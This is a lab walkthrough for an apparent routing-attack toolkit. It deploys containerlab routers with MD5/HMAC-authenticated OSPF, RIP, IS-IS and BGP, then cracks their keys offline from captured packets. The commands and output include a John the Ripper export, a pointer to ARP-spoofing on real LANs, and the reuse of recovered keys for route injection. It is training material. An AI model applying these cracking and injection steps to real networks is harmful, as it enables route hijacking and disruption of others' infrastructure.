# Auth-cracking lab — walkthrough

Routopsy's scanner finds *unauthenticated* speakers. When a speaker uses
cryptographic authentication (keyed-MD5 / HMAC), Routopsy skips it — it can't
inject without the key. `main.py --crack` closes that gap: capture the
authenticated packets, recompute each protocol's digest for every word in a
wordlist, and recover the key offline. With the key you can go back and inject
into the session the scanner had to skip.

This lab stands up authenticated speakers for every protocol Routopsy can crack
that a free routing daemon (FRRouting) can actually emit:

| Speaker | Address | Auth | Key |
|---------|---------|------|-----|
| `ospf`  | 10.99.99.1 | OSPFv2 keyed-MD5 (RFC 2328-D) | `ospfkey123` |
| `rip`   | 10.99.99.2 | RIPv2 keyed-MD5 (RFC 2082)    | `ripkey123` |
| `isis`  | 10.99.99.3 | IS-IS HMAC-MD5 (RFC 5304)     | `isiskey123` |
| `bgp1` / `bgp2` | 10.99.99.4 / .5 | BGP TCP-MD5 (RFC 2385) | `bgpkey123` |

> HSRP MD5 and EIGRP MD5 are Cisco-only and no free daemon emits them, so they
> can't be in a containerlab. Routopsy cracks them too — practise against the
> public sample captures linked at the end.

The keys above live in a tiny [`wordlist.txt`](wordlist.txt) in this directory
(mixed with chaff) so the commands below recover them immediately. Point
`--wordlist` at `rockyou.txt` for a realistic run.

## 1. Deploy

```bash
cd playground/containerlab/auth-cracking
./deploy.sh
```

`deploy.sh` creates the host bridge `clabcrack`, puts the host on
`10.99.99.254/24`, disables multicast snooping on the bridge (so the IGP
hellos flood to the host), and deploys the five FRR routers.

## 2. Crack the IGPs straight off the bridge

OSPF, RIP and IS-IS multicast their hellos, so you capture and crack them from
the host in one shot. Run from `routopsy-toolkit/`:

```bash
sudo .venv/bin/python main.py --crack --interface clabcrack \
  --wordlist ../playground/containerlab/auth-cracking/wordlist.txt \
  --scan-timeout 25
```

```
[+][OSPF] 10.99.99.1 - OSPFv2 keyed-MD5 (RFC 2328-D)  KEY RECOVERED: ospfkey123
[+][ISIS] 10.99.99.3 - IS-IS HMAC-MD5 (RFC 5304)      KEY RECOVERED: isiskey123
[+][RIP]  10.99.99.2 - RIPv2 keyed-MD5 (RFC 2082)     KEY RECOVERED: ripkey123
```

`--scan-timeout` bounds the live capture (RIP's periodic response is the
slowest, ~every 5 s here). You can also point `--pcap` at a capture you took
with `tcpdump -i clabcrack` instead of sniffing live.

## 3. Crack the BGP TCP-MD5 session

The two BGP peers talk **unicast** to each other, so their signed segments are
not flooded to the host port. Capture inside one peer, then crack the pcap.
Bouncing the session forces a fresh OPEN exchange so you don't wait for a
keepalive:

```bash
PID=$(sudo docker inspect -f '{{.State.Pid}}' clab-routopsycrack-bgp1)
sudo nsenter -t "$PID" -n tcpdump -ni eth1 -c8 -Z root -w /tmp/bgp.pcap tcp port 179 &
sudo docker exec clab-routopsycrack-bgp1 vtysh -c "clear bgp *"
wait

sudo .venv/bin/python main.py --crack --pcap /tmp/bgp.pcap \
  --wordlist ../playground/containerlab/auth-cracking/wordlist.txt
```

```
[+][BGP] 10.99.99.4 - BGP TCP-MD5 (RFC 2385)  KEY RECOVERED: bgpkey123
[+][BGP] 10.99.99.5 - BGP TCP-MD5 (RFC 2385)  KEY RECOVERED: bgpkey123
```

(On a real LAN you'd get the same segments by ARP-spoofing yourself into the
path between the peers, or off a SPAN port, instead of capturing on the box.)

## 4. Export to John the Ripper / a GPU rig

For a key that isn't in your wordlist, add `--john <file>` to write the hashes
in John the Ripper "jumbo" format and crack them off-host:

```bash
sudo .venv/bin/python main.py --crack --pcap /tmp/bgp.pcap --john hashes.txt
# then, on a box with a jumbo build of John:
john --format=tcp-md5 --wordlist=rockyou.txt hashes.txt
```

The formats emitted are `net-md5` (OSPF/RIP), `tcp-md5` (BGP), `hsrp` and
`eigrp`. `--wordlist` is optional when `--john` is given (export without
cracking in-tool).

## 5. Use the key

Now that the session is no longer a black box, feed the recovered key back into
the matching Routopsy attack with `--password` to inject into the authenticated
session — the step the scanner had to skip. See the per-protocol walkthroughs
([`ospf/`](../ospf), [`bgp/`](../bgp), …) for the inject/redirect commands.

## 6. Tear down

```bash
./destroy.sh
```

## HSRP and EIGRP

FRR can't emit HSRP or EIGRP MD5, so practise those against public captures
with known keys:

- **HSRP MD5** — the openwall HSRP test set, key `openwall`:
  <https://github.com/kholia/my-pcaps/tree/master/HSRP> (`HSRP-auth-md5-openwall.pcap`).
- **EIGRP MD5** — the kholia EIGRP test set, key `password12345`:
  <https://github.com/kholia/my-pcaps/tree/master/EIGRP>.

```bash
sudo .venv/bin/python main.py --crack --pcap HSRP-auth-md5-openwall.pcap --wordlist rockyou.txt
sudo .venv/bin/python main.py --crack --pcap eigrp.pcap --wordlist rockyou.txt
```
